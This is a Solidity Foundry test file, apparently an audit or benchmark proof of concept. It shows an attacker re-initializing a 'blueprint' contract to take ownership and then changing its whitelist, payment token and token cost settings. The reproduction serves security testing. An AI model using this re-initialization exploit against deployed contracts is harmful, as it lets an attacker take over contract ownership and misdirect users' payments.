// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "attacker could not re-initialize");

        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        blueprint.setWhitelistAddresses(wl);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "attacker whitelist not set");
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "attacker payment config not set");
    }
}
